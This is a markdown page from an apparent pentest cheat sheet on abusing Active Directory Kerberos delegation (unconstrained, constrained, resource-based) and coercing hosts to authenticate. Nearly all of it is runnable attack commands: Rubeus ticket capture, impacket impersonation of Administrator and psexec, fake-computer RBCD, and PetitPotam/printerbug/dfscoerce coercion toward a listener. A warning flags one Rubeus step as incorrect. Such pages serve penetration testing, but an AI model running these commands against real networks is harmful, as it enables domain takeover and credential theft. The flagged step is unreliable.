---
title: Delegation and coercion
description: Unconstrained, constrained and resource-based constrained delegation, and coercing a victim to authenticate to you.
status: needs-review
origin: privilege-escalation/active-directory-privesc.md §10, §17
related:
  - active-directory/acl-abuse
  - active-directory/pass-the-hash
sources:
  - impacket
---

## Kerberos delegation

```bash
# --- Unconstrained delegation ---  (computer can impersonate anyone who connects)
# Find: BloodHound / PowerView Get-DomainComputer -Unconstrained
# On a compromised unconstrained host: coerce a DC to auth, capture its TGT.
PS> .\Rubeus.exe monitor /interval:5
PS> .\Rubeus.exe asktgt /user:DC$ ... /ptt     # then DCSync
# Coerce with PetitPotam / printerbug / Coercer.

# --- Constrained delegation ---  (S4U2Self + S4U2Proxy to an allowed SPN)
impacket-findDelegation DOMAIN/USER:PASS -dc-ip DC_IP
impacket-getST -spn cifs/target.DOMAIN -impersonate Administrator DOMAIN/SVC -hashes :NTHASH
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass target.DOMAIN

# --- Resource-Based Constrained Delegation (RBCD) ---
# Need GenericWrite/WriteDACL over the TARGET computer object.
impacket-addcomputer DOMAIN/USER:PASS -computer-name 'FAKE$' -computer-pass 'Pass123'
impacket-rbcd -delegate-from 'FAKE$' -delegate-to 'TARGET$' -action write DOMAIN/USER:PASS
impacket-getST -spn cifs/TARGET.DOMAIN -impersonate Administrator 'DOMAIN/FAKE$:Pass123'
```

> [!WARNING]
> **Needs review:** in the unconstrained-delegation steps, `Rubeus.exe asktgt /user:DC$ ... /ptt`
> requests a new TGT and needs the account's password or key, which this
> scenario does not give you. A TGT captured by `monitor` is normally
> injected with `Rubeus.exe ptt /ticket:<base64 ticket>`.

## Coercion (force a victim to authenticate to you)

```bash
# combine with unconstrained delegation or ntlmrelayx
printerbug.py  'DOMAIN/USER:PASS'@TARGET LISTENER_IP           # MS-RPRN
PetitPotam.py  -u USER -p PASS -d DOMAIN LISTENER_IP TARGET    # MS-EFSR
dfscoerce.py   -u USER -p PASS -d DOMAIN LISTENER_IP TARGET    # MS-DFSNM
coercer coerce -u USER -p PASS -d DOMAIN -t TARGET -l LISTENER_IP   # tries many
```
